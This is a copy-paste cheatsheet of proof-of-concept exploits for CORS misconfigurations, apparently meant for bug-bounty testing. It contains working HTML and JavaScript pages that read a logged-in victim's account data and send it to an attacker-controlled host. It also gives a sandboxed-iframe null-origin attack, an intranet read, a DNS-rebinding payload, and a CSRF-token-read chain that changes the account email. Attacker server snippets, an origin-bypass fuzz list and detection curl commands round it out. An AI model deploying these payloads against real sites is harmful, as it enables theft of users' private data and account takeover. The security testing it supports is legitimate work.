# PoC Library & Cheatsheet

Copy-paste proofs-of-concept, one per misconfiguration, plus the origin test list and
detection one-liners. Replace `‹YOUR-HOST›` with your collaborator, `target.com`/
`api.target.com` with the real endpoint, and the exfil target with your logging host.
Demo against your own test account. Legend: `‹…›` placeholder · `⚑` gotcha · `★`.

---

## 0. Detection one-liners

```bash
# Does the endpoint reflect an arbitrary origin? (always send Origin)
curl -s -I -H 'Origin: https://evil.example' https://api.target.com/me \
  | grep -i 'access-control-allow-'

# Credentialed-theft check in one shot
curl -s -D- -o/dev/null -H 'Origin: https://evil.example' -H 'Cookie: session=‹s›' \
  https://api.target.com/me | grep -iE 'access-control-allow-(origin|credentials)'

# Preflight map
curl -s -I -X OPTIONS -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: PUT' \
  -H 'Access-Control-Request-Headers: content-type' https://api.target.com/me \
  | grep -i 'access-control-'
```
⚑ `curl` ignores ACAO — it only tells you what the server *says*. The actual read gate is
the browser; confirm real exploitation with the HTML PoCs below.

---

## 1. ★ Reflected origin + `ACAC:true` (credentialed theft)

Host this on your origin (`evil.com`) and open it as the logged-in victim.
```html
<!DOCTYPE html><script>
fetch('https://api.target.com/account/details',{credentials:'include'})
  .then(r=>r.text())
  .then(d=>fetch('https://‹YOUR-HOST›/c?d='+encodeURIComponent(d)))   // exfil to you
  .catch(e=>fetch('https://‹YOUR-HOST›/err?e='+e));
</script>
```
XHR variant (older targets / explicit `withCredentials`):
```html
<script>
var x=new XMLHttpRequest();
x.onload=function(){location='https://‹YOUR-HOST›/c?d='+btoa(this.responseText)};
x.open('GET','https://api.target.com/account/details',true);
x.withCredentials=true;
x.send();
</script>
```

## 2. ★ Trusted `null` origin (sandboxed iframe)

```html
<!DOCTYPE html>
<iframe sandbox="allow-scripts" srcdoc="
<script>
fetch('https://api.target.com/account/details',{credentials:'include'})
  .then(r=>r.text())
  .then(d=>fetch('https://‹YOUR-HOST›/c?d='+encodeURIComponent(d)));
</script>"></iframe>
```
PortSwigger-lab form (`data:` child + XHR + redirect exfil):
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
 src="data:text/html,<script>
var r=new XMLHttpRequest();
r.onload=function(){location='https://‹YOUR-HOST›/c?d='+encodeURIComponent(r.responseText)};
r.open('GET','https://api.target.com/account/details');
r.withCredentials=true;
r.send();
</script>"></iframe>
```

## 3. Broken-allowlist bypass (look-alike origin)

Same body as §1, but you **serve it from the accepted look-alike host** (wildcard DNS
`*.evil.com` → your IP). Pick the origin from the test list below; e.g. prefix bypass:
```
Serve the §1 page at:  https://target.com.evil.com/poc.html
```
Suffix bypass — register and serve from:
```
https://eviltarget.com/poc.html
```
Special-char (Safari) — serve from a wildcard-DNS sibling; the browser sends the char
`%60`-encoded:
```
https://target.com%60.evil.com/poc.html      (open in Safari)
```

## 4. `ACAO:*` internal/intranet read (no credentials)

Delivered to a user inside the network; no cookies required.
```html
<!DOCTYPE html><script>
fetch('http://wiki.target.local/api/export?all=1')          // no credentials:'include'
  .then(r=>r.text())
  .then(d=>fetch('https://‹YOUR-HOST›/i?d='+encodeURIComponent(d)));
</script>
```

## 5. DNS rebinding (internal host with Host/Origin check)

```html
<!-- served from rebind.evil.com (TTL 0, first → your IP, then flip → 127.0.0.1) -->
<script>
function pull(){fetch('http://rebind.evil.com:‹port›/admin/secrets')
  .then(r=>r.text()).then(d=>navigator.sendBeacon('https://‹YOUR-HOST›/r',d))
  .catch(()=>setTimeout(pull,1500));}           // retry until DNS rebinds to internal IP
setTimeout(pull,3000);
</script>
```
Use `Singularity of Origin` to automate the rebind + payload hosting.

## 6. CSRF-token read → state change (ATO chain)

```html
<!DOCTYPE html><script>
fetch('https://target.com/account',{credentials:'include'}).then(r=>r.text()).then(h=>{
  const t=h.match(/name="csrf"\s+value="([^"]+)"/)[1];
  fetch('https://target.com/account/email',{method:'POST',credentials:'include',
    headers:{'Content-Type':'application/x-www-form-urlencoded'},
    body:'csrf='+encodeURIComponent(t)+'&email=attacker@evil.test'});
});
</script>
```
⚑ Do the write only against your own test account; otherwise stop at the token read.

## 7. Minimal attacker server (serve PoC on a look-alike host)

```bash
# serve the current dir (put poc.html here) over the wildcard-DNS host
python3 -m http.server 80
# then point the victim at  https://target.com.evil.com/poc.html  (needs TLS for https origins)
# quick TLS:  caddy reverse-proxy / `caddy file-server` auto-HTTPS, or ngrok for a public https origin
```
Node one-file server that answers `/cors-poc` with the PoC (ubnt-style):
```js
require('http').createServer((q,s)=>{s.writeHead(200,{'Content-Type':'text/html'});
 s.end(q.url.startsWith('/cors-poc')?require('fs').readFileSync('poc.html'):'ok');
}).listen(80);
```

---

## Origin test list (walk one at a time; first to appear in ACAO is your origin)

```
https://evil.example                         # arbitrary reflection probe
null                                          # trusted-null probe
https://target.com.evil.com                   # prefix / no-end-anchor / substring
https://target.com.evil.com:443               # + explicit port
https://eviltarget.com                        # suffix / no-start-anchor
https://nottarget.com                         # suffix word-boundary
https://target.computer                       # prefix-no-dot
https://apixtarget.com                        # unescaped-dot (regex api.target.com)
https://api-target.com                        # unescaped-dot variant
https://target.com.                           # trailing dot
https://target.com@evil.com                   # userinfo @
https://evil.com\@target.com                  # backslash userinfo
https://target.com%40evil.com                 # encoded @
http://target.com                             # scheme downgrade / TLS break
http://sub.target.com                         # http subdomain trust
https://target.com:1337                        # port confusion
https://evil.com#.target.com                   # fragment smuggle
https://target.com_.evil.com                   # underscore (all browsers)
https://target.com%60.evil.com                 # backtick (Safari)
https://target.com%7b.evil.com                 # { (Safari / subset)
https://target.com%21.evil.com                 # ! (Safari / subset)
https://target.com%0b.evil.com                 # vtab split
https://tаrget.com                             # IDN homograph (Cyrillic а)
https://127.0.0.1  http://localhost  http://[::1]  http://0.0.0.0   # IP/localhost trust
https://‹anything›.target.com                  # subdomain-wildcard (then chain XSS/takeover)
```

Burp Intruder / Repeater: set `Origin` to `§FUZZ§`, load the list, grep responses for
`Access-Control-Allow-Origin: §value§` reflected back **and** `Access-Control-Allow-
Credentials: true`.

---

## Decision cheatsheet

| Response you see | Do this |
|------------------|---------|
| ACAO echoes your junk origin + `ACAC:true` | §1 PoC → read test account → ATO |
| `ACAO: null` (+`ACAC:true`) | §2 sandboxed iframe |
| Fixed trusted origin only | walk the test list → §3 from the accepted host; else chain XSS/takeover |
| `ACAO:*`, no creds, sensitive/internal | §4 (+ §5 rebinding if Host-checked) |
| `ACAO:*` + `ACAC:true` | ⚑ false positive — verify in browser, report as wildcard only |
| reflected ACAO, no `Vary: Origin`, CDN | note cache-poisoning (`05` §5) |

---

### Sources
- [PortSwigger CORS labs (basic reflection, trusted null, trusted insecure protocols)](https://portswigger.net/web-security/cors)
- [Intigriti — CORS exploitation PoCs](https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-cors-misconfiguration-vulnerabilities)
- [NCCGroup — Singularity of Origin (DNS rebinding)](https://github.com/nccgroup/singularity)
